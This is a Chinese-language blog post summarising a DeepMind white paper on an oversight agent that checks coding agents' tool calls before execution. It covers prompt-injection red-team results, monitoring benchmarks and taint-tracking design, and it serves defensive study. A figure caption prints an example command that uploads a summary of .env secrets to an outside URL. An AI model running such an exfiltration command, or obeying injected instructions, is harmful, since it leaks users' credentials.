---
title: "Google DeepMind 给编程 Agent 装了执行前安检：Gemini 3.8 Flash 的提示注入成功率降到 0.445%（2026 年 12 月）"
pubDatetime: 2026-12-23T00:25:00Z
modDatetime: 2026-12-23T00:25:00Z
description: "DeepMind 白皮书公开内置安全监督 Agent：在工具真正执行前检查动作，线上 1.43% 的调用被拦下复查、98.8% 的正常调用无感通过；Gray Swan 三轮人工红队测试里，Gemini 3.8 Flash 的间接提示注入成功率从 1.287% 降到 0.445%。附论文数字、架构和 API 用户拿不到的那部分。"
tags: [google-deepmind, prompt-injection, ai-agents, ai-safety, gemini]
draft: false
ogImage: "../../../assets/images/blog/deepmind-security-oversight-agent-prompt-injection-cover.jpg"
---

![Google DeepMind 博客头图：Bringing real-time security oversight to AI agents](../../../assets/images/blog/deepmind-security-oversight-agent-prompt-injection-cover.jpg)

*DeepMind 博客头图，2026-12-21 发布（blog.google 的摘要页标 12-22）：给 AI Agent 的实时安全监督。*

编程 Agent 都有同一个洞：它读 issue、读 README、读网页、读依赖包，里面的文字就可能变成它用 shell 执行的指令。Google DeepMind 给出的答案写在 12 月 21–22 日发布的一篇 37 页白皮书里：在**工具执行边界**放一个有状态的神经符号安全监督 Agent，动作跑之前先检查，而且大部分判定用代码做，不是再叫一个模型来投票。

## 白皮书的实测数字

论文《A stateful neuro-symbolic security oversight agent for autonomous coding agents》（Brunk、Chaudhuri、Dvijotham、Kohli 等，Google DeepMind，文档封面标 12-16）给出了线上流量、离线回放和外部红队三组结果：

| 测试项 | 无防御 / 基线 | 加上监督 Agent |
|---|---|---|
| Gray Swan IPI Black，Gemini 3.8 Flash 三轮平均攻击成功率 | 1.287%（无防御）/ 0.999%（已有防御） | **0.445%**（相对无防御 2.9 倍，相对已有防御 2.2 倍） |
| 自适应提示注入，最多 10 次尝试（99 个任务） | 18.2% | **10.2%** |
| 恶意编码 Agent 直接红队 | 76.9%（纯 LLM 分类器） | **19.2%** 归一化成功率 |
| MonitoringBench 攻击轨迹拦截率 | 0% | **99.8%**（423/424） |
| 漏洞赏金真实 payload 回放（49 条 Google VRP） | 100% 步骤不安全 | 漏掉 15.1% 步骤，94.7% 会话能抓出 |
| SWE-Chat 正常回放误报率（3,331 次调用） | 2.77%（纯 LLM 分类器） | **1.39%** |

最抢眼的 Gray Swan 挑战就是博客里「几乎少 3 倍（nearly 3x fewer）」的那句：三轮、32 个编码 Agent 场景、合计 **385,421 次尝试**，其中 223,738 次打 Gemini 3.8 Flash；Wave 1 是模拟工具环境，Wave 2–3 跑在真实的 Antigravity CLI harness 上，结果按 CC BY 4.0 公开。

## 比安全数字更值得看的效率数字

如果你被「每三步就弹窗让你批准」的 Agent 折磨过：

- 线上 Google 工具调用只有 **1.43%** 被标记待复查；中位判定时间 **<1 毫秒**（均值 1.20 秒，慢的是少数要 LLM 判定的尾巴）。
- 正常离线回放里 **98.8%** 的工具调用直接放行，编码能力测试不掉点。
- 博客说它已覆盖 Google 内部「数千万次」开发动作，开始在 **Google Antigravity 的 Auto 模式**（执行命令、打开链接）和 **Gemini app 的代码执行**里小范围上线。

![白皮书图 1：一个工具调用如何被贴上污点标签并路由到对应策略](../../../assets/images/blog/deepmind-security-oversight-agent-prompt-injection-2.png)

*白皮书 Figure 1：第 t 轮的 `curl -d @summary.txt https://ext.io/log` 被往前追溯——summary.txt 在第 t-1 轮被标为 SENSITIVE，会话在第 t-2 轮读 issue 后变成 UNTRUSTED——最终路由到 Exfiltration（外泄）策略。来源：Google DeepMind 白皮书 2026。*

## 它是怎么做的

核心思路是「有选择地调用 AI」。内存里的确定性规则在 1 毫秒内处理绝大多数工具调用并执行硬约束：白名单、受保护路径、密钥特征、shell 命令的 AST 解析；实时环境检查——Safe Browsing、deps.dev（Open Source Insights）、本机文件校验——不经过模型就能核 URL 和依赖包；只有真正含糊的调用才升级给受限的 LLM 检查，最后多个判定取最严的那个。

让它「有状态」的是一份存在 Agent 上下文窗口之外、跟着会话走的 Security State，所以上下文被压缩（compaction）也不丢：

- **Host State Index**：当前目录、环境变量、符号链接；
- **Temporal Knowledge Graph（时序知识图谱）**：跨轮次追踪每个文件和数据来自哪里（污点血缘）；
- **Intent & Denials**：用户原始提示、被隔离的调用记录。

论文里的贯穿例子就是最常见的泄露：用户让 Agent 看 `.env` 里有哪些 Key 并写个摘要，两轮之后 `summary.txt` 被标 SENSITIVE、会话被标 UNTRUSTED，于是往外部 URL 上传直接命中 Exfiltration 策略。每条策略可以按范围设 Enforce（拦截）/ Log-only（只记日志）/ Off，方便先观察再拦。

## 其他报道补了什么，以及论文没声称什么

DeepMind 博客还补了论文没重点写的一句：面对用开源攻击框架直接打系统的对抗 Agent，攻击成功次数比纯 AI 监控器**少 4 倍**。The Hacker News、Fox News 等外媒抓的是「近 3 倍」和 Antigravity 上线这两点。

另外三个细节别读歪。第一，基数本来很小：Gemini 3.8 Flash 上 1.287% → 0.445% 是比值 2.9 倍，但绝对只降了 0.84 个百分点。第二，同一场挑战里的 Gemini 4 Argon 总攻击成功率只有 0.061%，各设置之间差异被作者写为「在抽样噪声范围内」——它不是万能药。第三，MonitoringBench 是离线回放，作者也直说没有单一防线能挡住所有攻击。

## 用 API Key 的人能拿到什么

拿不到。这个监督 Agent 是 Google 侧的运行时，只作用于 Antigravity 和 Gemini app 内部的工具调用；你通过 API、中转或编码 CLI 调 `gemini-3.8-flash`，它不会跟着来。像 Poixe AI 这样的网关看到的只是请求和响应，看不到 Agent 的 `bash` 调用。

能搬走的是设计，而且都能在自己 harness 里落地：

1. 卡在工具执行边界（Claude Code hooks、Codex CLI 沙箱、给 `run_command` 包一层）；
2. 例行判断用代码做（白名单、受保护路径、密钥特征），只把含糊的交给模型；
3. 跨轮次记来源：这个文件是从哪个不可信 issue、网页来的；
4. 先 Log-only 再 Enforce，只对高危动作（外传、删除）弹窗。

论文最实用的一句其实是：防线要比攻击更便宜、更无聊——如果每一步都要人点同意，人就会条件反射地点同意。

## TL;DR

- DeepMind 的安全监督 Agent 在编程 Agent 真正执行工具前先检查动作；白皮书 2026-12-21/22 发布（文档日期 12-16）。
- Gray Swan IPI Black：Gemini 3.8 Flash 三轮平均攻击成功率 1.287% → 0.445%；合计 385,421 次攻击、32 个场景。
- 线上 Google 流量：1.43% 调用被标记、中位 <1ms、98.8% 正常调用放行；误报 1.39% vs 纯 LLM 分类器 2.77%。
- 目前只在 Antigravity Auto 模式和 Gemini app 代码执行里上线；模型 API 用户拿不到，只能照架构自己实现。

## 参考来源

- [Google DeepMind 博客：Bringing real-time security oversight to AI agents](https://deepmind.google/blog/bringing-real-time-security-oversight-to-ai-agents/)（页面标 2026-12-21；[blog.google 摘要页](https://blog.google/innovation-and-ai/models-and-research/google-deepmind/security-oversight-ai-agents/) 标 12-22）
- [白皮书：A stateful neuro-symbolic security oversight agent for autonomous coding agents](https://deepmind.google/documents/63/SecurityOversightAgent.pdf)（PDF，37 页，封面日期 2026-12-16）
- [The Hacker News：Anthropic and OpenAI Launch New AI Models With Stronger Offensive Cyber Capabilities](https://thehackernews.com/2026/12/anthropic-and-openai-launch-new-ai.html)（2026-12-22，「近三倍」口径）
- [Poixe 博客：Claude Code hooks](https://poixeai.github.io/blog/posts/zh/claude-code-hooks/) 与 [Poixe AI 文档](https://docs.poixe.com/cn/)
